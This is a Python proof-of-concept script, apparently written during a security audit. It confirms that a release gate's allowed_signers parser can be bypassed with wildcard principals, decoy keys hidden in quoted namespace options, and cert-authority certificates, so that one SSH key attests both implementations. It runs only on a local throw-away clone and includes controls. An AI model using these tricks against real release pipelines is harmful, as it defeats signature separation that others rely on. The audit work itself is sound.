#!/usr/bin/env python3
"""PoC R-01: verify_rc1_gate.parse_ssh_allowed_signers() diverges from the OpenSSH allowed_signers grammar, so the
D22-FIX-15 "disjoint Go/Rust keys" and "key separation from ALLOWED_SIGNERS" checks can be bypassed while
`ssh-keygen -Y verify` (which the gate trusts for the signature) accepts the signatures.

Runs the REAL gate CLI (copied from the audited commit) on a throw-away v1.0.0-rc1-labelled clone:
  A) ONE key signs go+rust; implementer-signers adds a documented OpenSSH wildcard line `*@seallink.invalid <key>`
  B) ONE key signs go+rust; each principal's real key hides behind decoy tokens inside a quoted namespaces="..." option
  C) ONE user key signs go+rust through two OpenSSH certificates from two listed CAs (`cert-authority`)
  D) a RELEASE key (listed in --release-signers) signs the rust attestation; hidden behind a quoted-option decoy
Controls: the same shared key listed plainly -> rejected; the release key listed plainly -> rejected.
Run from the repo root:  /tmp/claude-1001/s/461165892664/scratchpad/venv312/bin/python <this file>
"""
from __future__ import annotations

import shutil
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import rc1lib as L  # noqa: E402


def main() -> int:
    work = L.DEFAULT_WORK / "poc" / "signers"
    if work.exists():
        shutil.rmtree(work)
    clone = L.ensure_clone(work)
    G = L.load_gate(clone / "tools" / "verify_rc1_gate.py")
    tag = "v1.0.0-rc1"
    tree, _ = L.make_tree(work, clone, tag, tag, G)
    rt = L.stage_runner(work, clone)
    K = work / "keys"
    L.gen_keys(K, ["go", "rust", "shared", "ca1", "ca2", "localrelease"])
    nd = L.canonical_ndjson(work)
    dg = L.digests(G, tree, tag)
    gp, rp = L.IMPL["go"]["principal"], L.IMPL["rust"]["principal"]
    ns = f'namespaces="{L.NS}"'
    sh = L.pub(K, "shared")

    def gate(signers: str, man: dict, rel: Path | None = None):
        rc, out = L.gate_cli(rt, tree, tag, nd, manifest=man, imp_signers=signers, rel_signers=rel)
        return rc, L.last_line(out)

    res = {}
    one_key = L.build_manifest(K, tag, dg, L.CANON_SHA, L.CANON_ROWS, sign_keys={"go": "shared", "rust": "shared"})
    res["control_plain_shared"] = gate(f"{gp} {ns} {sh}\n{rp} {ns} {sh}\n", one_key)
    res["A_wildcard"] = gate(L.honest_signers(K) + f"*@seallink.invalid {ns} {sh}\n", one_key)
    res["B_quoted_option_decoy"] = gate(f'{gp} namespaces="{L.NS},x ssh-ed25519 AAAAdecoyGO" {sh}\n'
                                        f'{rp} namespaces="{L.NS},x ssh-ed25519 AAAAdecoyRUST" {sh}\n', one_key)
    for lang, ca in (("go", "ca1"), ("rust", "ca2")):
        shutil.copyfile(K / "shared", K / f"shared_{lang}")
        (K / f"shared_{lang}").chmod(0o600)
        shutil.copyfile(K / "shared.pub", K / f"shared_{lang}.pub")
        L.run(["ssh-keygen", "-q", "-s", K / ca, "-I", f"{lang}-cert", "-n", L.IMPL[lang]["principal"], "-V", "-1d:+3650d", K / f"shared_{lang}.pub"])
    cert_man = L.build_manifest(K, tag, dg, L.CANON_SHA, L.CANON_ROWS, sign_keys={"go": "shared_go-cert.pub", "rust": "shared_rust-cert.pub"})
    res["C_cert_authority"] = gate(f'{gp} cert-authority,{ns} {L.pub(K, "ca1")}\n{rp} cert-authority,{ns} {L.pub(K, "ca2")}\n', cert_man)
    relf = work / "ALLOWED_SIGNERS+localrelease"
    relf.write_text((rt / "ALLOWED_SIGNERS").read_text() + f'maintainer2@seallink.invalid namespaces="git" {L.pub(K, "localrelease")}\n')
    rel_man = L.build_manifest(K, tag, dg, L.CANON_SHA, L.CANON_ROWS, sign_keys={"go": "go", "rust": "localrelease"})
    go_line = L.honest_signers(K).split("\n")[0]
    res["control_release_key_plain"] = gate(f"{go_line}\n{rp} {ns} {L.pub(K, 'localrelease')}\n", rel_man, relf)
    res["D_release_key_decoy"] = gate(f'{go_line}\n{rp} namespaces="{L.NS},x ssh-ed25519 AAAAdecoy" {L.pub(K, "localrelease")}\n', rel_man, relf)
    # what ssh-keygen says about the two signatures in scenario A (same key fingerprint)
    fps = []
    for e, p in zip(one_key["implementations"], (gp, rp)):
        f = work / "s.sig"
        f.write_text(e["attestation_sig"])
        (work / "sig").write_text(L.honest_signers(K) + f"*@seallink.invalid {ns} {sh}\n")
        pl = L.payload(tag, e["language"], e["repo_commit"], e["toolchain"], L.CANON_ROWS, L.CANON_SHA, dg)
        o = L.run(["ssh-keygen", "-Y", "verify", "-f", work / "sig", "-I", p, "-n", L.NS, "-s", f], inp=pl, check=False)
        fps.append((o.stdout + o.stderr).decode().strip())
    for k, (rc, msg) in res.items():
        print(f"{k:28s} exit={rc} :: {msg[:150]}")
    for x in fps:
        print("ssh-keygen:", x)
    bypass = all(res[k][0] == 0 for k in ("A_wildcard", "B_quoted_option_decoy", "C_cert_authority", "D_release_key_decoy"))
    controls = res["control_plain_shared"][0] != 0 and "share an SSH public key" in res["control_plain_shared"][1] \
        and res["control_release_key_plain"][0] != 0 and "MUST NOT reuse" in res["control_release_key_plain"][1]
    if bypass and controls:
        print("RESULT: CONFIRMED -- gate exits 0 when ONE ssh key attests go+rust (wildcard / quoted-option decoy / cert-authority) "
              "and when a release key attests rust (decoy); plain-listed controls are rejected")
        return 0
    print(f"RESULT: NOT-CONFIRMED -- bypass={bypass} controls={controls}")
    return 1


if __name__ == "__main__":
    try:
        sys.exit(main())
    except Exception as exc:  # noqa: BLE001
        print(f"RESULT: NOT-CONFIRMED -- error: {exc}")
        sys.exit(2)
